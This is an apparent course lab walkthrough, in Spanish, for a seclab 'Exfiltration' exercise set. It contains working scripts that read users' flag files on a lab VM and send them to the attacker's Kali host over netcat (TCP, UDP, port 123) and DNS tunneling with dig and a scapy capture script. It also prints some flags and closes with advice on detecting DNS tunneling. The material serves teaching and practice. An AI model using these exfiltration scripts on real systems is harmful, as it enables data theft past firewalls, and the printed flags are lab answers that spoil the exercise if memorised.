# G2 - Exfiltration

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Necesita la VM (`10.168.192.7`) y que Kali escuche en su propia IP (`KALI_IP` abajo, ajustar
> a la IP real de tu Kali en la red del lab). El ejercicio 5 ya lo pude decodificar sin tocar
> nada en vivo (dejo el flag), el resto hay que capturarlo en el momento.
>
> 📍 **Todo este archivo corre en Kali** — los bloques "escuchar" corren en tu propia
> terminal de Kali; los `ex.sh` que empiezan con `cat >` también se *crean* en Kali, pero su
> contenido es el script que termina ejecutándose **en la VM** (lo sube el `httpx` de abajo).

**Antes de arrancar**, confirmá tu IP real de Kali en la red del lab — todos los `ex.sh` de abajo
tienen `KALI_IP="10.168.192.2"` hardcodeado como ejemplo, pero si tu IP real es otra, el `nc`
que corre en la VM nunca te va a encontrar (y vas a ver timeouts sin ningún error claro):

```bash
ip addr show | grep "inet " | grep -v 127.0.0.1
```

Si lo que te tira ahí no es `10.168.192.2`, reemplazá `KALI_IP` en cada `ex.sh` de este archivo
por tu IP real antes de copiarlo.

---

## 1. Call Home (TCP directo)

```bash
# En Kali: escuchar
nc -lvnp 4444 | tee alice_flag.txt
```

```bash
# Script a subir, corre en la VM
cat > ex.sh << 'EOF'
#!/bin/sh
KALI_IP="10.168.192.2"
KALI_PORT="4444"
nc -w 3 "$KALI_IP" "$KALI_PORT" < /home/alice/alice_flag
EOF

httpx -m POST -d user 'alice' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

---

## 2. Weak Firewall (puerto 80)

**Flag: `seclab{Th3 aDMiN DID nOt dOuBLE cHEcK wha7 Cha7GpT Gav3 Him!}`**

**Importante el orden**: levantar el listener de Kali ANTES de mandar el `httpx`. Si lo mandás
primero, el server ejecuta el script, intenta conectarse a tu Kali en el puerto 80, no te
encuentra escuchando, y el POST se cuelga hasta el timeout (`ReadTimeout: timed out`).

```bash
nc -lvnp 80
```

📍 **En otra pestaña de Kali**, con el `nc` de arriba ya corriendo:

```bash
cat > ex.sh << 'EOF'
#!/bin/sh
KALI_IP="10.168.192.2"
KALI_PORT=80
nc -w 3 "$KALI_IP" "$KALI_PORT" < /home/bob/bob_flag
EOF

httpx -m POST -d user 'bob' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

> Confirmado en vivo: este script **tal cual** (sin forzar ningún puerto de origen) funciona —
> la conexión sale con un puerto efímero random y el firewall la deja pasar igual. Si en tu
> primer intento te da `ReadTimeout: timed out` con el listener ya arriba y la IP confirmada
> correcta, probablemente sea solo un hiccup transitorio del lab — reintentá una vez más antes
> de sospechar de un problema real.

---

## 3. Forgotten (UDP)

**Flag: `seclab{SOM30nE ForGo7 To bLock UDP t00}`**

📍 **Primero el listener, sin salir todavía** (`nc -u -l -p` sin `-v` no imprime nada, pero ya
está escuchando — no es que se cuelgue):

```bash
nc -u -l -p 4444
```

**Antes de subir nada**, si venís con `ReadTimeout`/`ConnectTimeout` alternados (no siempre el
mismo error), puede ser que el problema no sea el script sino la conexión TCP de `httpx` contra
el puerto 80 de la VM. Confirmá IP/ruta y conectividad real:

```bash
ip -br -4 addr
ip route get 10.168.192.7
nc -vz -w 3 10.168.192.7 80
```

- `ip route get` te tiene que mostrar `src 10.168.192.2` (tu `KALI_IP` real) — si da otra IP,
  reemplazala en todos los `ex.sh` de este archivo.
- Si `nc -vz` conecta (`succeeded!` / `open`), hay comunicación HTTP con la VM y el problema está
  del lado del servicio que ejecuta el script en la VM (puede tardar/reiniciar intermitentemente —
  reintentar varias veces seguidas). Si da timeout, el problema es de red/ruta antes de llegar a
  mandar el script, no del script en sí.

> **Confirmado en vivo: `nc -vz -w 3 10.168.192.7 80` da `Connection timed out`** — el puerto 80 de
> la VM no responde en absoluto a nivel TCP. Esto NO es un problema de Kali ni del script: en el
> ejercicio 2 (Weak Firewall) ese mismo puerto 80 de esa misma VM respondió sin problema más
> temprano en esta sesión. Que ahora ni siquiera abra la conexión significa que la instancia de la
> VM se cayó, se reinició, o el scenario de seclab expiró — no que haya algo mal en tu red o en
> `ex.sh`. Revisá en la página de seclab que el scenario siga **"running"** (si se reinició capaz
> hasta cambió de IP) y, si hace falta, reiniciá/relanzá la instancia desde ahí antes de reintentar
> cualquier `httpx` de este archivo.
>
> **Causa real confirmada (log de consola de la VM)**: al reiniciar el scenario aparecen mensajes
> `watchdog: BUG: soft lockup - CPU#N stuck for Ns!` apuntando a `containerd-shim` — es el kernel
> del host avisando que una CPU estuvo bloqueada decenas/cientos de segundos. Es sobrecarga de la
> infraestructura del lab (el host que corre los contenedores de seclab), no algo relacionado con
> Kali, con `ex.sh`, ni con UDP vs TCP. Mientras el scenario esté recién reiniciado (`Scenario ...
> ready. Happy hacking!` reciente en el log) va a andar mejor; si vuelve a congelarse, reiniciar el
> scenario de nuevo desde la página es la única solución real.

📍 **En otra pestaña**, con el listener de arriba ya corriendo:

```bash
cat > ex.sh << 'EOF'
#!/bin/sh
KALI_IP="10.168.192.2"
KALI_PORT=4444
nc -u -w 3 "$KALI_IP" "$KALI_PORT" < /home/charlie/charlie_flag
EOF

httpx -m POST -d user 'charlie' -d script "$(base64 -w0 ex.sh)" http://10.168.192.7:80
```

> Si con el listener confirmado corriendo (`sudo lsof -i :4444` muestra el proceso `nc` ahí) esto
> da `ReadTimeout: timed out` en **varios** intentos seguidos (no un hiccup aislado), el problema
> probablemente es que `nc -u -w 3` tarda más en cerrarse de lo que espera el cliente `httpx` —
> algunas implementaciones de `nc` en modo UDP no cierran apenas termina de mandar el archivo.
> Reemplazar el `nc` por un socket Python que manda el archivo en un solo `sendto()` y cierra al
> toque evita ese problema:
>
> ```bash
> cat > ex.sh << 'EOF'
> #!/bin/sh
> python3 - << 'PY'
> import socket
> with open("/home/charlie/charlie_flag", "rb") as f:
>     data = f.read()
> s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
> s.sendto(data, ("10.168.192.2", 4444))
> s.close()
> PY
> EOF
>
> httpx -m POST -d user 'charlie' -d script "$(base64 -w0 ex.sh)" http://10.168.192.7:80
> ```
>
> También agregá `-w0` a `base64` (sin eso puede meter saltos de línea en el valor del form y
> romper el POST). Si después de confirmar IP/ruta/conectividad y usar `-w0` seguís alternando
> `ReadTimeout`/`ConnectTimeout`, probablemente no es nada que puedas arreglar desde Kali — es el
> servicio de la VM que ejecuta los scripts colgándose/reiniciando intermitentemente. Reintentar
> en loop suele destrabarlo:
>
> ```bash
> for i in 1 2 3 4 5; do
>   httpx -m POST -d user 'charlie' -d script "$(base64 -w0 ex.sh)" http://10.168.192.7:80 && break
>   echo "intento $i fallo, reintentando en 3s..."
>   sleep 3
> done
> ```

---

## 4. What Time Is (puerto NTP 123)

```bash
nc -u -l -p 123
```

```bash
cat > ex.sh << 'EOF'
#!/bin/sh
KALI_IP="10.168.192.2"
KALI_PORT=123
nc -u -w 3 "$KALI_IP" "$KALI_PORT" < /home/darleen/darleen_flag
EOF

httpx -m POST -d user 'darleen' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

---

## 5. Flag.com (exfiltración por DNS)

**Flag: `seclab{L34kINg D4TA iN DNS Qu3rIes, Cl3aveR}`**

> El admin bloqueó todo puerto TCP y UDP (inbound y outbound) salvo el saliente de DNS, y además
> puso un analizador de tráfico en capa L4: si mandás algo que no sea estrictamente una query DNS
> (`dig`/`nslookup` con el flag en base64 en el nombre), el firewall lo bloquea igual aunque vaya
> por el puerto correcto. No hace falta montar un name server real en Kali — un `nc` escuchando en
> el puerto UDP de DNS alcanza para recibir las queries.
>
> **El flag es por-instancia y se randomiza** — el que estaba antes acá (tomado de un write-up de
> referencia) no sirve para tu instancia. Hay que capturarlo en vivo: primero probá `ex.sh` local
> en Kali (el tip de la consigna) para confirmar que el script arma bien las queries antes de
> subirlo a la VM.

El flag suele entrar entero en una sola etiqueta DNS (límite 63 caracteres), así que no hace
falta fragmentarlo: un solo `dig` con el flag en base64 como subdominio alcanza. `nc` recibe bien
la query, el problema es leerla de la pantalla a mano (los separadores del protocolo DNS salen
como símbolos no imprimibles mezclados con el base64). Para evitar transcribir mal, grabamos la
salida cruda de `nc` a un archivo con `tee` y extraemos el base64 de ahí con `strings`+`grep`.

📍 **Terminal 1 — listener, grabando a archivo**:

```bash
sudo nc -lvnup 53 | stdbuf -o0 tee /tmp/dns_raw.bin
```

> `stdbuf -o0` es importante: sin eso, `tee` bufferiza su escritura al archivo (no es una terminal)
> y si cortás `nc` con `Ctrl+C` antes de que ese buffer se vuelque, el archivo queda incompleto o
> vacío aunque la query sí haya llegado (confirmado en vivo: la query se veía en pantalla pero
> `/tmp/dns_raw.bin` no tenía nada útil para extraer). Con `-o0` cada byte se escribe al toque.

📍 **Terminal 2 — antes de nada, prueba local** (como pide el tip de la consigna; apuntá el `dig`
a `127.0.0.1` para probar contra tu propio listener de arriba):

```bash
echo -n "TEST-FLAG-12345" > /tmp/prueba_flag
FLAG=$(cat /tmp/prueba_flag | base64 | tr -d '=\n')
dig @127.0.0.1 "${FLAG}.exfil.test"
```

📍 **Terminal 3 (o cortá el `nc` con Ctrl+C después de ver la query) — extraer del archivo**:

```bash
strings /tmp/dns_raw.bin | grep -oE '[A-Za-z0-9+/=]+exfil(test|com)' | sed -E 's/exfil(test|com)$//' | base64 -d
echo
```

Si imprime `TEST-FLAG-12345`, el mecanismo anda. Reiniciá el listener (`sudo nc -lvnup 53 |
stdbuf -o0 tee /tmp/dns_raw.bin` de nuevo, borrá `/tmp/dns_raw.bin` antes si querés no mezclar con
la prueba anterior) y pasá al real:

📍 **Terminal 2 — real, contra la VM**:

```bash
cat > ex_eve.sh << 'EOF'
#!/bin/sh
FLAG=$(cat /home/eve/eve_flag | base64 | tr -d '=\n')
dig @10.168.192.2 "${FLAG}.exfil.com"
EOF
chmod +x ex_eve.sh

httpx -m POST -d user 'eve' -d script "$(base64 -w0 ex_eve.sh)" http://10.168.192.7:80
```

Y de nuevo, para decodificar sin transcribir nada a mano:

```bash
strings /tmp/dns_raw.bin | grep -oE '[A-Za-z0-9+/=]+exfil(test|com)' | sed -E 's/exfil(test|com)$//' | base64 -d
echo
```

> Igual que en el ejercicio 3: si el scenario viene de un soft lockup / recién reiniciado, puede
> fallar con timeout sin que sea culpa del script — reintentar o esperar a que la VM se estabilice.

> **Alternativa si el flag no entra en una sola etiqueta** (más de ~63 caracteres en base64): hay
> un script con `scapy` que fragmenta en varias queries con sufijo `.tmp` y las reordena
> automáticamente — ver el ejercicio 6 (Chop Chop) más abajo, que ya resuelve ese caso.

---

## 6. Chop Chop (igual, con más datos por query)

Acá el flag no entra en una sola etiqueta DNS, así que hay que fragmentarlo en varias queries con
sufijo `.tmp` y reordenarlas — un script con `scapy` hace todo eso solo (junta los labels antes
del `.tmp` de cada query, sin importar si vienen en uno o dos fragmentos, y decodifica):

```bash
cat > /tmp/g2_dns_capture.py << 'EOF'
import base64
from scapy.all import sniff, DNSQR

parts = {}

def handle(pkt):
    if pkt.haslayer(DNSQR):
        qname = pkt[DNSQR].qname.decode(errors="replace").rstrip(".")
        labels = qname.split(".")
        if not labels or labels[-1] != "tmp":
            return  # ruido de fondo (DNS normal del sistema), no es nuestra exfiltración
        labels = labels[:-1]
        parts[pkt.time] = "".join(labels)
        print("query:", qname)

print("Escuchando UDP/53... (lanza ahora el httpx de abajo en otra terminal)")
sniff(filter="udp port 53", prn=handle, timeout=30)

b64str = "".join(parts[t] for t in sorted(parts))
print("\nbase64 concatenado:", b64str)
padding = "=" * (-len(b64str) % 4)
try:
    print("decodificado:", base64.b64decode(b64str + padding).decode(errors="replace"))
except Exception as e:
    print("no se pudo decodear directo, revisar manualmente:", e)
EOF
sudo python3 /tmp/g2_dns_capture.py
```

Si falta `scapy`: `sudo apt install -y python3-scapy`.

El flag de finn es muy grande para una sola query. El script que sube a la VM es en **Python**
(más cómodo que bash para base64 + queries) — importante configurar `dig` sin timeouts ni retries
largos (`+time=1 +retry=0`), porque tu Kali no tiene un server DNS real respondiendo esas queries,
así que cada una va a esperar el timeout completo igual: sin eso, el script se pasa de los 5
segundos que te da el ejecutor y lo corta a la mitad.

```bash
cat > ex.sh << 'EOF'
#!/usr/bin/env python3
import base64
import subprocess

KALI_IP = "10.168.192.2"
CHUNK = 63  # limite de una etiqueta DNS

with open("/home/finn/finn_flag", "rb") as f:
    enc = base64.b64encode(f.read()).decode().rstrip("=")

labels = [enc[i:i + CHUNK] for i in range(0, len(enc), CHUNK)]

# agrupamos de a 2 etiquetas por query (126 caracteres de datos, dentro del limite de 253 del nombre)
for i in range(0, len(labels), 2):
    qname = ".".join(labels[i:i + 2]) + ".tmp"
    subprocess.run(
        ["dig", "+notcp", "+nosearch", "+retry=0", "+time=1", f"@{KALI_IP}", qname, "A"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
EOF
chmod +x ex.sh
```

**Paso 0 — probar local primero** (con el capturador de arriba ya escuchando, apuntando a vos
mismo en vez de a la VM):

```bash
echo -n "flag de prueba mas largo que una sola etiqueta DNS de 63 caracteres para forzar el split" > /tmp/prueba_flag_grande
sed -e "s#/home/finn/finn_flag#/tmp/prueba_flag_grande#" -e 's/10\.168\.192\.2/127.0.0.1/' ex.sh > ex_local_test.py
chmod +x ex_local_test.py
./ex_local_test.py
```

Si el capturador decodifica el texto de prueba completo, subí el real:

```bash
httpx -m POST -d user 'finn' -d script "$(base64 -w0 ex.sh)" http://10.168.192.7:80
```

> **Pregunta de la consigna — nombre de la técnica y prevención**: esto es **exfiltración de datos
> por túnel de DNS (DNS tunneling)** — usar el campo `QNAME` de consultas DNS legítimas como canal
> encubierto para sacar datos, abusando de que casi ningún firewall bloquea DNS saliente. Como
> admin de red, para prevenirlo/detectarlo: limitar qué hosts pueden resolver DNS directo a
> servidores externos (forzar que todo pase por un resolver interno que vos controlás), loggear y
> alertar por volumen anormal de queries o nombres de dominio muy largos/con entropía alta
> (aspecto de datos codificados en base64, no de un hostname real), limitar la tasa de queries por
> host, y usar un IDS/IPS con reglas específicas para DNS tunneling (longitud de subdominio,
> cantidad de labels, frecuencia).
